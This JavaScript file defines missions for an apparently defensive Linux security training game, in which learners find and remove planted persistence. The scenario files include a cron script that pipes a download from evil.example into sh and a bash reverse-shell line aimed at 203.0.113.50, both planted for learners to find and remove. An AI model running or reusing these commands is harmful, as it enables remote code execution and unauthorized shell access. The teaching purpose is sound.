// Campaign scenarios. Objective checks read the live session; they do not
// include the solution commands (those live in solutions.js for the test).

import { ANALYST, BASE_PROCS, buildFs, peek } from './engine.js';

const HINT_COST = 15;

function d(path, mode, uid, gid) {
  return { path, type: 'dir', mode, uid, gid };
}
function f(path, mode, uid, gid, content) {
  return { path, type: 'file', mode, uid, gid, content };
}

function base() {
  return [
    d('/', 0o755, 0, 0),
    d('/home', 0o755, 0, 0),
    d('/home/analyst', 0o755, 1000, 1000),
    d('/tmp', 0o1777, 0, 0),
    d('/etc', 0o755, 0, 0),
    d('/var', 0o755, 0, 0),
    d('/var/log', 0o755, 0, 0),
    d('/usr', 0o755, 0, 0),
    d('/usr/bin', 0o755, 0, 0),
    d('/usr/local', 0o755, 0, 0),
    d('/usr/local/bin', 0o755, 0, 0),
    d('/root', 0o700, 0, 0),
    d('/srv', 0o755, 0, 0),
    f('/usr/bin/passwd', 0o4755, 0, 0, '#!/bin/sh\n# legitimate password tool\n'),
    f('/etc/hostname', 0o644, 0, 0, 'academy\n'),
    f('/etc/passwd', 0o644, 0, 0, [
      'root:x:0:0:root:/root:/bin/bash',
      'analyst:x:1000:1000:Analyst:/home/analyst:/bin/bash',
      'deploy:x:1001:1001:Deploy:/home/deploy:/bin/bash',
      'www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin',
      '',
    ].join('\n')),
  ];
}

function scenario(extra, procs = BASE_PROCS) {
  return { fs: buildFs(base().concat(extra)), cwd: '/home/analyst', user: ANALYST, procs };
}

function inv(session) {
  return session.transcript.flatMap((t) => t.invocations.map((i) => ({
    ...i,
    line: t.line,
    cwdAfter: t.cwdAfter,
  })));
}

function hasFlag(argv, ch) {
  return argv.some((a) => {
    if (ch === 'a' && (a === '--all' || a === '--almost-all')) return true;
    return a.startsWith('-') && !a.startsWith('--') && a.slice(1).includes(ch);
  });
}

function text(session, path) {
  const node = peek(session, path);
  return node && node.type === 'file' ? node.content : null;
}

function modeOf(session, path) {
  const node = peek(session, path);
  return node ? node.mode & 0o7777 : null;
}

function syslog() {
  const lines = ['Nov 30 00:00:01 academy kernel: BOOTOK kernel start'];
  for (let n = 2; n <= 19; n++) {
    lines.push(`Nov 30 00:00:${String(n).padStart(2, '0')} academy kernel: service tick ${n}`);
  }
  lines.push('Nov 30 00:00:20 academy kernel: SHUTDOWN complete');
  return lines.join('\n') + '\n';
}

function authLog({ ip, decoy, user, from }) {
  const lines = [];
  for (let i = 0; i < 8; i++) {
    lines.push(`Nov 30 02:${String(i).padStart(2, '0')}:01 academy sshd[${2000 + i}]: Failed password for root from ${ip} port ${41000 + i} ssh2`);
  }
  lines.push(`Nov 30 02:08:01 academy sshd[2100]: Failed password for admin from ${decoy} port 42000 ssh2`);
  lines.push(`Nov 30 02:09:11 academy sshd[2101]: Accepted password for ${user} from ${from} port 22 ssh2`);
  lines.push('Nov 30 02:10:00 academy sudo: analyst : TTY=pts/0 ; USER=root ; COMMAND=/usr/bin/ls');
  return lines.join('\n') + '\n';
}

const GOOD_KEY = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGoodKey analyst@laptop';
const DEPLOY_KEY = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDeployKey deploy@lab';

export const MISSIONS = [
  {
    id: 'orientation',
    title: 'Orientation',
    tier: 'Recruit',
    xp: 100,
    summary: 'Learn who you are, where you are, and how to read a file.',
    briefing: 'You just landed a shell on the training range. The case notes are somewhere in your home directory. Find them and read the briefing.',
    debrief: 'pwd prints the working directory, ls lists it, cd moves you, and cat prints a file. man ls (or help ls) is the short manual. Almost every later mission is these four ideas plus one new tool.',
    ...scenario([
      f('/home/analyst/readme.txt', 0o644, 1000, 1000, 'Welcome to the lab. Your case notes are in the cases directory.\n'),
      d('/home/analyst/cases', 0o755, 1000, 1000),
      f('/home/analyst/cases/briefing.txt', 0o644, 1000, 1000, 'Operation Lantern\nA training range is online. Confirm you can read this file.\n'),
    ]),
    objectives: [
      {
        id: 'whoami',
        text: 'Print your username',
        hints: ['There is a command that answers "who am I?"', 'Run whoami'],
        explain: 'whoami prints the effective user. On this range you are analyst.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'whoami' && i.stdout.trim() === 'analyst'),
      },
      {
        id: 'pwd',
        text: 'Print the working directory',
        hints: ['The command is three letters: print working directory.', 'Run pwd'],
        explain: 'pwd prints the folder your shell is standing in. A path that starts with / is absolute, measured from the root of the disk.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'pwd' && i.code === 0 && i.stdout.includes('/home/analyst')),
      },
      {
        id: 'man',
        text: 'Open the manual for ls',
        hints: ['man <command> shows a short manual. help does the same here.', 'Run man ls'],
        explain: 'man is how you remind yourself of flags. In this lab, help ls is the same page.',
        check: (s) => inv(s).some((i) => (i.argv[0] === 'man' || i.argv[0] === 'help') && i.argv[1] === 'ls' && i.code === 0),
      },
      {
        id: 'ls',
        text: 'List your home directory and spot the case notes',
        hints: ['ls prints names in the current directory.', 'Run ls and look for readme.txt or cases.'],
        explain: 'ls shows names only. Directories and files look the same until you add -l.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'ls' && i.code === 0 && (i.stdout.includes('readme.txt') || i.stdout.includes('cases'))),
      },
      {
        id: 'cd',
        text: 'Move into the cases directory',
        hints: ['cd means change directory.', 'cd cases'],
        explain: 'cd cases is a relative path: it starts from where you are. cd /home/analyst/cases is the absolute form and works from anywhere.',
        check: (s) => s.transcript.some((t) => t.cwdAfter === '/home/analyst/cases' && t.invocations.some((i) => i.argv[0] === 'cd' && i.code === 0)),
      },
      {
        id: 'cat',
        text: 'Read briefing.txt',
        hints: ['cat prints a whole file.', 'cat briefing.txt once you are inside cases, or cat cases/briefing.txt from home.'],
        explain: 'cat streams the file to the terminal. You should see the words Operation Lantern.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'cat' && i.stdout.includes('Operation Lantern')),
      },
    ],
  },
  {
    id: 'hidden-files',
    title: 'Hidden Files',
    tier: 'Recruit',
    xp: 110,
    summary: 'Names that start with a dot stay out of a normal listing.',
    briefing: 'A token was stashed in your home directory, but ls does not show it. Hidden names start with a dot. Reveal the file and read the token.',
    debrief: 'ls skips dotfiles unless you pass -a (or -la). Attackers love .config, .ssh, and directories named .cache. file tells you what kind of thing a path is before you cat it.',
    ...scenario([
      f('/home/analyst/notes.txt', 0o644, 1000, 1000, 'Nothing to see here. Or is there?\n'),
      f('/home/analyst/.bashrc', 0o644, 1000, 1000, "# analyst bashrc\nalias ll='ls -la'\n"),
      f('/home/analyst/.secret', 0o600, 1000, 1000, 'FLAG{shadow-file}\nThe operator hid the token in a dotfile.\n'),
    ]),
    objectives: [
      {
        id: 'lsa',
        text: 'List hidden names in your home directory',
        hints: ['The flag is -a, alone or combined as -la.', 'Run ls -a'],
        explain: 'ls -a shows . and .. plus every dotfile. -l adds the permission string, owner, and size.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'ls' && hasFlag(i.argv, 'a') && i.stdout.includes('.secret')),
      },
      {
        id: 'file',
        text: 'Identify what .secret is',
        hints: ['file <path> guesses the type.', 'file .secret'],
        explain: 'file reads a little of the contents and tells you "ASCII text", "directory", or "shell script" so you do not cat a binary by surprise.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'file' && i.argv.some((a) => a.endsWith('.secret')) && i.stdout.includes('ASCII text')),
      },
      {
        id: 'read',
        text: 'Read the hidden token',
        hints: ['cat works on dotfiles the same way as normal files.', 'cat .secret'],
        explain: 'The token is FLAG{shadow-file}. Dotfiles are not encrypted. They are just omitted from the default listing.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'cat' && i.stdout.includes('FLAG{shadow-file}')),
      },
    ],
  },
  {
    id: 'pipes',
    title: 'Pipes and Filters',
    tier: 'Recruit',
    xp: 120,
    summary: 'Cut a column, sort it, and collapse duplicates.',
    briefing: 'roster.csv has one person per line: name,team. Some names repeat. Build one pipeline that prints each name once, in order. Then count the lines in the file.',
    debrief: 'A pipe | connects stdout of one command to stdin of the next. cut -d, -f1 keeps the first column, sort orders the lines, and uniq only collapses duplicates that are already adjacent — which is why the sort has to come first. wc -l counts newline characters.',
    ...scenario([
      f('/home/analyst/roster.csv', 0o644, 1000, 1000, 'alice,ops\nbob,ops\nalice,admin\ncarol,sec\n'),
    ]),
    objectives: [
      {
        id: 'pipeline',
        text: 'Print each unique name once, using cut, sort, and uniq',
        hints: [
          'Split on the comma, then sort, then uniq.',
          'cut -d, -f1 roster.csv | sort | uniq',
        ],
        explain: 'The pipeline prints alice, bob, and carol. uniq needs sorted input because it only compares neighboring lines.',
        check: (s) => s.transcript.some((t) => {
          const names = t.invocations.map((i) => i.argv[0]);
          return names.includes('cut') && names.includes('sort') && names.includes('uniq') && t.stdout === 'alice\nbob\ncarol\n';
        }),
      },
      {
        id: 'wc',
        text: 'Count the lines in roster.csv',
        hints: ['wc -l counts lines.', 'wc -l roster.csv'],
        explain: 'wc -l reports 4, one per row. The full wc command also counts words and bytes.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'wc' && hasFlag(i.argv, 'l') && i.stdout.includes('4') && i.stdout.includes('roster.csv')),
      },
    ],
  },
  {
    id: 'read-log',
    title: 'Reading a Log',
    tier: 'Operator',
    xp: 120,
    summary: 'Look at the start, the end, and the length of a log before you read all of it.',
    briefing: 'A service log is at /var/log/syslog. Real logs are long. Check the beginning, the end, and how many lines it has, then open the whole file.',
    debrief: 'head shows the start, tail shows the end, wc -l tells you how big the file is, and less (in this lab) prints the whole thing. On a real host, less would let you scroll without dumping a million lines into the terminal.',
    ...scenario([
      f('/var/log/syslog', 0o644, 0, 0, syslog()),
    ]),
    objectives: [
      {
        id: 'head',
        text: 'Show the first lines, including the boot marker',
        hints: ['head prints the top of a file. -n chooses how many lines.', 'head -n 5 /var/log/syslog'],
        explain: 'The first line contains BOOTOK. Analysts start at the top when they want the boot or the earliest event.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'head' && i.stdout.includes('BOOTOK')),
      },
      {
        id: 'tail',
        text: 'Show the last lines, including the shutdown marker',
        hints: ['tail is the opposite of head.', 'tail -n 5 /var/log/syslog'],
        explain: 'SHUTDOWN complete is the last line. tail is the usual way to see what a service just did.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'tail' && i.stdout.includes('SHUTDOWN')),
      },
      {
        id: 'count',
        text: 'Count the lines in the log',
        hints: ['You already used wc -l on the roster.', 'wc -l /var/log/syslog'],
        explain: 'The log is 20 lines. Knowing the size tells you whether you can cat it or should keep filtering.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'wc' && hasFlag(i.argv, 'l') && i.stdout.includes('20')),
      },
      {
        id: 'less',
        text: 'Open the full log',
        hints: ['less file shows the whole file in this lab.', 'less /var/log/syslog'],
        explain: 'less is the pager you will see on real Linux. Here it prints the file so the phone terminal stays simple.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'less' && i.stdout.includes('BOOTOK') && i.stdout.includes('SHUTDOWN')),
      },
    ],
  },
  {
    id: 'brute-force',
    title: 'Brute Force',
    tier: 'Operator',
    xp: 140,
    summary: 'Find the address that failed SSH the most times.',
    briefing: 'Someone guessed passwords against SSH. The evidence is /var/log/auth.log. Find the IP address responsible for the most "Failed password" lines and save just that address in /home/analyst/attacker.txt.',
    debrief: 'grep prints only the lines you asked for. Counting repeats by eye is enough when one address dominates. echo IP > attacker.txt writes that line into a new file (one > truncates, >> would append). On a real log you would follow with sort | uniq -c | sort -n.',
    ...scenario([
      f('/var/log/auth.log', 0o644, 0, 0, authLog({
        ip: '203.0.113.66',
        decoy: '198.51.100.23',
        user: 'analyst',
        from: '10.0.0.8',
      })),
    ]),
    objectives: [
      {
        id: 'grep',
        text: 'Search the auth log for failed passwords and see the attacking IP',
        hints: [
          'grep PATTERN file prints matching lines.',
          'Try grep "Failed password" /var/log/auth.log and compare the from addresses. For an exact IP, grep -F is safer because a bare dot is a regex.',
        ],
        explain: '203.0.113.66 failed over and over. 198.51.100.23 failed once, and 10.0.0.8 logged in successfully. The noisy address is the brute force.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'grep' && i.stdout.includes('Failed password') && i.stdout.includes('203.0.113.66')),
      },
      {
        id: 'save',
        text: 'Save that IP alone into /home/analyst/attacker.txt',
        hints: [
          'echo writes text. > sends it into a file instead of the screen.',
          'echo 203.0.113.66 > /home/analyst/attacker.txt',
        ],
        explain: 'The file now contains the indicator you would hand to a firewall or a ticket. > creates or replaces the file. >> would have added a line.',
        check: (s) => (text(s, '/home/analyst/attacker.txt') || '').trim() === '203.0.113.66',
      },
    ],
  },
  {
    id: 'planted-cron',
    title: 'Planted Cron',
    tier: 'Operator',
    xp: 150,
    summary: 'A scheduled job is relaunching a script in /tmp.',
    briefing: 'Persistence often hides in /etc/cron.d. Read the jobs, follow the script path, and delete both the job and the script. Leave the legitimate backup job alone. Deleting root-owned files needs sudo.',
    debrief: 'cron runs commands on a clock, as root if the job says so. The malicious unit called a hidden script under /tmp/.cache. sudo runs one command as root. This lab does not ask for a password. Remember: sudo echo hi > /etc/file does not work, because your shell opens the file before sudo starts. sudo rm does work.',
    ...scenario([
      d('/etc/cron.d', 0o755, 0, 0),
      f('/etc/cron.d/backup', 0o644, 0, 0, '0 2 * * * root /usr/bin/backup\n'),
      f('/etc/cron.d/sysupdate', 0o644, 0, 0, '* * * * * root /tmp/.cache/update.sh\n'),
      d('/tmp/.cache', 0o755, 0, 0),
      f('/tmp/.cache/update.sh', 0o755, 0, 0, '#!/bin/sh\ncurl http://evil.example/shell.sh | sh\n'),
    ]),
    objectives: [
      {
        id: 'read-cron',
        text: 'Read the malicious cron job',
        hints: ['List /etc/cron.d, then cat the job that does not look like a backup.', 'cat /etc/cron.d/sysupdate'],
        explain: 'The sysupdate job runs /tmp/.cache/update.sh every minute as root. The backup job is the legitimate one.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'cat' && i.stdout.includes('/tmp/.cache/update.sh')),
      },
      {
        id: 'read-script',
        text: 'Read the script that job launches',
        hints: ['The path was inside the cron file. cat that path.', 'cat /tmp/.cache/update.sh'],
        explain: 'The script downloads and runs a remote payload. The directory name .cache is hidden from a normal ls of /tmp, but the full path still works.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'cat' && i.stdout.includes('evil.example')),
      },
      {
        id: 'remove',
        text: 'Delete the cron job and the script',
        hints: [
          'rm removes a file. Root owns these, so prefix the command with sudo.',
          'sudo rm /etc/cron.d/sysupdate and sudo rm /tmp/.cache/update.sh',
        ],
        explain: 'Both files are gone, so the next minute will not relaunch the payload. The backup job is still in place.',
        check: (s) => !peek(s, '/etc/cron.d/sysupdate') && !peek(s, '/tmp/.cache/update.sh') && !!peek(s, '/etc/cron.d/backup'),
      },
    ],
  },
  {
    id: 'private-key',
    title: 'Private Key',
    tier: 'Operator',
    xp: 130,
    summary: 'An SSH private key is readable by everyone.',
    briefing: 'Your SSH folder is hidden in home. The private key must be mode 600 (only you can read and write). The public key can stay world-readable.',
    debrief: 'chmod changes permission bits. 600 is rw-------. A private key that is 644 (rw-r--r--) can be copied by any local user. ls -l shows the bits as letters: r read, w write, x execute, in three groups of owner, group, everyone else.',
    ...scenario([
      d('/home/analyst/.ssh', 0o700, 1000, 1000),
      f('/home/analyst/.ssh/id_rsa', 0o644, 1000, 1000, '-----BEGIN OPENSSH PRIVATE KEY-----\nlab-private-key\n-----END OPENSSH PRIVATE KEY-----\n'),
      f('/home/analyst/.ssh/id_rsa.pub', 0o644, 1000, 1000, 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAnalystPub analyst@academy\n'),
    ]),
    objectives: [
      {
        id: 'find-key',
        text: 'List the hidden SSH directory and its files',
        hints: ['Dot directories need ls -a. Then ls -l .ssh to see modes.', 'ls -a and then ls -l .ssh'],
        explain: 'id_rsa is the private key. The listing shows rw-r--r--, which is 644: everyone can read it.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'ls' && i.stdout.includes('id_rsa')),
      },
      {
        id: 'lock',
        text: 'Set the private key to mode 600',
        hints: [
          'chmod takes an octal mode or a symbolic one like u=rw,go=',
          'chmod 600 .ssh/id_rsa',
        ],
        explain: '600 means owner read and write, and no access for the group or anyone else. That is the mode ssh expects on a private key.',
        check: (s) => modeOf(s, '/home/analyst/.ssh/id_rsa') === 0o600,
      },
    ],
  },
  {
    id: 'permissions',
    title: 'Permission Clinic',
    tier: 'Operator',
    xp: 140,
    summary: 'Fix a world-writable web file, script, and drop folder.',
    briefing: 'Three paths in your home are too open. Set www/index.html to 644, www/app.sh to 755, and the dropbox directory to 755. You own them, so sudo is not required.',
    debrief: '644 is the usual file: owner writes, everyone else can read. 755 is the usual directory or script: owner writes, everyone else can read and enter (or execute). 666 and 777 let any account change the file. World-writable web roots are a common way to plant a backdoor.',
    ...scenario([
      d('/home/analyst/www', 0o755, 1000, 1000),
      f('/home/analyst/www/index.html', 0o666, 1000, 1000, '<h1>Lab</h1>\n'),
      f('/home/analyst/www/app.sh', 0o777, 1000, 1000, '#!/bin/sh\necho ok\n'),
      d('/home/analyst/dropbox', 0o777, 1000, 1000),
      f('/home/analyst/dropbox/readme.txt', 0o644, 1000, 1000, 'Drop files here.\n'),
    ]),
    objectives: [
      {
        id: 'html',
        text: 'Make www/index.html mode 644',
        hints: ['ls -l www shows the current modes.', 'chmod 644 www/index.html'],
        explain: '644 is rw-r--r--. Visitors can read the page and only the owner can change it.',
        check: (s) => modeOf(s, '/home/analyst/www/index.html') === 0o644,
      },
      {
        id: 'script',
        text: 'Make www/app.sh mode 755',
        hints: ['Scripts that should run, but not be edited by others, are 755.', 'chmod 755 www/app.sh'],
        explain: '755 is rwxr-xr-x. The owner can edit the script. Everyone else can run it and cannot rewrite it.',
        check: (s) => modeOf(s, '/home/analyst/www/app.sh') === 0o755,
      },
      {
        id: 'dir',
        text: 'Make the dropbox directory mode 755',
        hints: ['chmod works on directories too.', 'chmod 755 dropbox'],
        explain: 'A 777 directory lets any user add, rename, or delete files inside it. 755 lets them enter and read, but only the owner can change the listing.',
        check: (s) => modeOf(s, '/home/analyst/dropbox') === 0o755,
      },
    ],
  },
  {
    id: 'suid-hunt',
    title: 'SUID Hunt',
    tier: 'Hunter',
    xp: 160,
    summary: 'Find a binary that runs as root no matter who starts it.',
    briefing: 'SUID root programs run as root even when you start them. /usr/bin/passwd is supposed to be SUID. Hunt for a SUID file that is not the password tool, and delete it. Do not remove /usr/bin/passwd.',
    debrief: 'find -perm -4000 matches files with the SUID bit set. In ls -l that bit shows up as an s where the owner execute bit is: rwsr-xr-x. A SUID binary in /usr/local is a classic backdoor: whoever runs it becomes root. find does not hide dotfiles, so a leading dot will not save the attacker.',
    ...scenario([
      f('/usr/local/bin/.updater', 0o4755, 0, 0, '#!/bin/sh\necho pwned\n'),
    ]),
    objectives: [
      {
        id: 'find',
        text: 'Search for SUID files and spot the unexpected one',
        hints: [
          'find PATH -type f -perm -4000 lists regular files with the SUID bit.',
          'find /usr -type f -perm -4000',
        ],
        explain: '/usr/bin/passwd is legitimate. /usr/local/bin/.updater is not part of the system and is SUID root.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'find' && i.argv.includes('-perm') && i.stdout.includes('/usr/local/bin/.updater') && i.stdout.includes('/usr/bin/passwd')),
      },
      {
        id: 'remove',
        text: 'Delete the planted SUID binary and leave passwd alone',
        hints: ['Root owns the file, so rm needs sudo. Only delete the one under /usr/local.', 'sudo rm /usr/local/bin/.updater'],
        explain: 'The backdoor is gone. passwd is still SUID, which is what lets a normal user change their own password safely.',
        check: (s) => !peek(s, '/usr/local/bin/.updater') && modeOf(s, '/usr/bin/passwd') === 0o4755,
      },
    ],
  },
  {
    id: 'rogue-process',
    title: 'Rogue Process',
    tier: 'Hunter',
    xp: 150,
    summary: 'A miner is running as root. Stop it.',
    briefing: 'The ticket says CPU is pegged. List processes, find the one that does not belong, and stop it. Pid 1 is init. Do not kill it.',
    debrief: 'ps lists processes: pid, state, user, and the command line. kill PID sends TERM. kill -9 is the harsher KILL. You can only signal a process you own, unless you are root. The miner was root, so sudo kill was required. Killing the process does not remove the cron job or binary that would start it again. That is the next kind of hunt.',
    ...scenario([], BASE_PROCS.concat([
      { pid: 1337, uid: 0, stat: 'R', cmd: '/tmp/.cache/xmrig --donate-level 1' },
    ])),
    objectives: [
      {
        id: 'ps',
        text: 'List processes and find the miner',
        hints: ['ps prints the process table.', 'ps'],
        explain: 'Pid 1337 is /tmp/.cache/xmrig running as root. The other rows are init, sshd, and your shell.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'ps' && i.stdout.includes('xmrig') && i.stdout.includes('1337')),
      },
      {
        id: 'kill',
        text: 'Stop pid 1337',
        hints: ['kill needs a pid. A root process needs sudo.', 'sudo kill 1337'],
        explain: 'The miner is gone from the process table. sudo was required because the process owner was root.',
        check: (s) => !s.procs.some((p) => p.pid === 1337) && s.procs.some((p) => p.pid === 1),
      },
    ],
  },
  {
    id: 'ioc-sweep',
    title: 'IOC Sweep',
    tier: 'Hunter',
    xp: 150,
    summary: 'Search every log for an IP and a hostname.',
    briefing: 'Threat intel dropped two indicators: IP 198.51.100.77 and hostname EvilHost. Read intel.txt, search all of /var/log, and save the matching lines to /home/analyst/iocs.txt. Use a recursive search and show line numbers. The hostname search should ignore case.',
    debrief: 'grep -r walks a directory. -n adds the line number, which is what you paste into a ticket. -i ignores case so EvilHost and evilhost both match. > writes the output to a file and >> adds more lines. A dot in a regex matches any character, so grep -F is the precise tool when the pattern is an IP.',
    ...scenario([
      f('/home/analyst/intel.txt', 0o644, 1000, 1000, 'Threat intel\nIndicator IP: 198.51.100.77\nHostname: EvilHost\nSave every matching log line to /home/analyst/iocs.txt\n'),
      d('/var/log/nginx', 0o755, 0, 0),
      f('/var/log/nginx/access.log', 0o644, 0, 0, [
        '10.0.0.8 - - [30/Nov/2026:03:01:00] "GET / HTTP/1.1" 200 12',
        '198.51.100.77 - - [30/Nov/2026:03:02:11] "GET /admin HTTP/1.1" 404 9',
        '10.0.0.8 - - [30/Nov/2026:03:03:00] "GET /health HTTP/1.1" 200 2',
        '',
      ].join('\n')),
      f('/var/log/syslog', 0o644, 0, 0, 'Nov 30 03:04:00 academy named[80]: query from 10.0.0.8\nNov 30 03:05:12 academy named[80]: unusual lookup EvilHost from 198.51.100.77\n'),
      f('/var/log/auth.log', 0o644, 0, 0, 'Nov 30 03:00:01 academy sshd[300]: Accepted password for analyst from 10.0.0.8 port 22 ssh2\n'),
    ]),
    objectives: [
      {
        id: 'ip',
        text: 'Recursively search /var/log for the IP and show line numbers',
        hints: [
          'grep -r walks directories. -n prints numbers.',
          'grep -r -n 198.51.100.77 /var/log',
        ],
        explain: 'The IP shows up in the nginx access log and in syslog. -r is what makes grep descend into /var/log/nginx instead of stopping at the directory.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'grep' && hasFlag(i.argv, 'r') && hasFlag(i.argv, 'n') && i.argv.includes('198.51.100.77') && i.stdout.includes('/var/log/nginx/access.log')),
      },
      {
        id: 'host',
        text: 'Search for the hostname without caring about case',
        hints: ['-i ignores case.', 'grep -r -i evilhost /var/log'],
        explain: 'The log says EvilHost. -i makes evilhost match it. Case-sensitive search would have missed the line.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'grep' && hasFlag(i.argv, 'i') && i.stdout.toLowerCase().includes('evilhost')),
      },
      {
        id: 'save',
        text: 'Save both matching paths into /home/analyst/iocs.txt',
        hints: [
          'Redirect grep with > for the first search and >> for the second.',
          'grep -r -n 198.51.100.77 /var/log > iocs.txt then append the hostname search with >> iocs.txt',
        ],
        explain: 'iocs.txt now holds the evidence: which file, which line, and the matching text. That is the note you attach to an incident.',
        check: (s) => {
          const body = text(s, '/home/analyst/iocs.txt') || '';
          return body.includes('/var/log/nginx/access.log') && body.includes('/var/log/syslog');
        },
      },
    ],
  },
  {
    id: 'ownership',
    title: 'Ownership',
    tier: 'Hunter',
    xp: 140,
    summary: 'Case files are owned by the wrong accounts.',
    briefing: 'The files in /srv/case should be owned by analyst:analyst. One belongs to root, the other to www-data. Only root can give a file away, so you will need sudo chown.',
    debrief: 'Every file has a user and a group. chown user:group path sets both. A normal user cannot chown, even for their own files, because that could give a file to someone else or escape a disk quota. sudo chown analyst:analyst file is the fix. ls -l shows the owner and group in the columns after the permission bits.',
    ...scenario([
      d('/srv/case', 0o755, 0, 0),
      f('/srv/case/report.txt', 0o644, 0, 0, 'Quarterly findings\n'),
      f('/srv/case/notes.txt', 0o644, 33, 33, 'Collected by the web user\n'),
    ]),
    objectives: [
      {
        id: 'look',
        text: 'Inspect owners with a long listing',
        hints: ['ls -l prints owner and group.', 'ls -l /srv/case'],
        explain: 'report.txt is root:root. notes.txt is www-data:www-data. The names come from /etc/passwd and the group list.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'ls' && hasFlag(i.argv, 'l') && i.stdout.includes('report.txt') && i.stdout.includes('www-data')),
      },
      {
        id: 'report',
        text: 'Give report.txt to analyst:analyst',
        hints: ['chown USER:GROUP path. You are not root.', 'sudo chown analyst:analyst /srv/case/report.txt'],
        explain: 'chown without sudo fails with Operation not permitted. With sudo, the file owner and group are both analyst.',
        check: (s) => {
          const node = peek(s, '/srv/case/report.txt');
          return !!node && node.uid === 1000 && node.gid === 1000;
        },
      },
      {
        id: 'notes',
        text: 'Give notes.txt to analyst:analyst',
        hints: ['The same chown command works for the second file. You can also pass both paths at once.', 'sudo chown analyst:analyst /srv/case/notes.txt'],
        explain: 'www-data is the account a web server uses. A case file left owned by that account is a sign the upload or the collector was the web user, not you.',
        check: (s) => {
          const node = peek(s, '/srv/case/notes.txt');
          return !!node && node.uid === 1000 && node.gid === 1000;
        },
      },
    ],
  },
  {
    id: 'compromised-home',
    title: 'Compromised Home',
    tier: 'Responder',
    xp: 170,
    summary: 'Your home directory is starting a payload and trusting an extra SSH key.',
    briefing: 'The analyst account was used by someone else. Clean three things. The bashrc should keep only this line: alias ll=\'ls -la\'. The authorized_keys file should keep only this line: ' + GOOD_KEY + '. Delete the payload script the bashrc was launching. You own these files.',
    debrief: 'Shell startup files and authorized_keys are persistence. .bashrc runs every time you log in, so a hidden source line re-infects you. authorized_keys is a list of public keys that may log in without a password. echo text > file replaces a file you are allowed to write. rm deletes the payload. None of this needs sudo when you own the files.',
    ...scenario([
      f('/home/analyst/.bashrc', 0o644, 1000, 1000, "# analyst config\nalias ll='ls -la'\n. /home/analyst/.config/.hidden/payload.sh\n"),
      d('/home/analyst/.config', 0o755, 1000, 1000),
      d('/home/analyst/.config/.hidden', 0o755, 1000, 1000),
      f('/home/analyst/.config/.hidden/payload.sh', 0o755, 1000, 1000, '#!/bin/sh\n# reverse shell left by an intruder\nbash -i >& /dev/tcp/203.0.113.50/4444 0>&1\n'),
      d('/home/analyst/.ssh', 0o700, 1000, 1000),
      f('/home/analyst/.ssh/authorized_keys', 0o644, 1000, 1000, GOOD_KEY + '\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBadKey attacker@unknown\n'),
    ]),
    objectives: [
      {
        id: 'reveal',
        text: 'Reveal the hidden names in your home directory',
        hints: ['ls -a shows dotfiles such as .bashrc and .ssh.', 'ls -a'],
        explain: '.bashrc runs at login. .ssh holds keys. .config is where the extra payload directory is hiding.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'ls' && hasFlag(i.argv, 'a') && i.stdout.includes('.bashrc')),
      },
      {
        id: 'payload',
        text: 'Delete the payload script',
        hints: ['Read .bashrc to learn the path, then rm it.', 'rm .config/.hidden/payload.sh'],
        explain: 'The script was a reverse shell aimed at 203.0.113.50. Deleting it stops that binary from existing. You still need to stop bashrc from calling it.',
        check: (s) => !peek(s, '/home/analyst/.config/.hidden/payload.sh'),
      },
      {
        id: 'bashrc',
        text: 'Remove the payload line from .bashrc and keep the alias',
        hints: [
          'echo can rewrite a file you own. One > replaces the whole file.',
          "echo \"alias ll='ls -la'\" > .bashrc",
        ],
        explain: 'A login will now only set the alias. The source line that launched the payload is gone.',
        check: (s) => {
          const body = text(s, '/home/analyst/.bashrc') || '';
          return body.includes("alias ll='ls -la'") && !body.includes('payload.sh');
        },
      },
      {
        id: 'keys',
        text: 'Leave only your own key in authorized_keys',
        hints: [
          'Rewrite the file so the attacker key is not in it. Keep the key from the briefing.',
          'echo "' + GOOD_KEY + '" > .ssh/authorized_keys',
        ],
        explain: 'SSH will accept a login from any public key listed in authorized_keys. The attacker key is gone. Yours remains.',
        check: (s) => {
          const body = text(s, '/home/analyst/.ssh/authorized_keys') || '';
          return body.includes('IGoodKey') && !body.includes('IBadKey');
        },
      },
    ],
  },
  {
    id: 'nightowl',
    title: 'Capstone: Night Owl',
    tier: 'Responder',
    xp: 220,
    summary: 'A full intrusion: brute force, a miner, cron, a SUID helper, and a stolen deploy key.',
    briefing: 'You are on call. Deploy was brute-forced, a miner is running, and something keeps bringing it back. Do all of this: identify the attacking IP from /var/log/auth.log; stop the miner; remove its cron job and script; set /home/deploy/.ssh/id_rsa to mode 600; delete the unexpected SUID file but leave /usr/bin/passwd in place; remove /home/deploy/.ssh/authorized_keys (deploy will reinstall ' + DEPLOY_KEY + '); write a report at /home/analyst/report.txt that contains the attacking IP and the word contained. Root-owned objects need sudo.',
    debrief: 'Incident response is a checklist, not a single command. You identified the source IP, killed the running process, removed the two persistence mechanisms (cron and SUID), locked the private key, and cut off the extra SSH trust. The report file is the record another analyst can read. Real cases add forensics and a rebuild. The commands are the same ones you just practiced.',
    ...scenario([
      f('/home/analyst/briefing.txt', 0o644, 1000, 1000, 'Night Owl\nSee the mission card for the checklist. Evidence starts in /var/log/auth.log.\n'),
      f('/var/log/auth.log', 0o644, 0, 0, authLog({
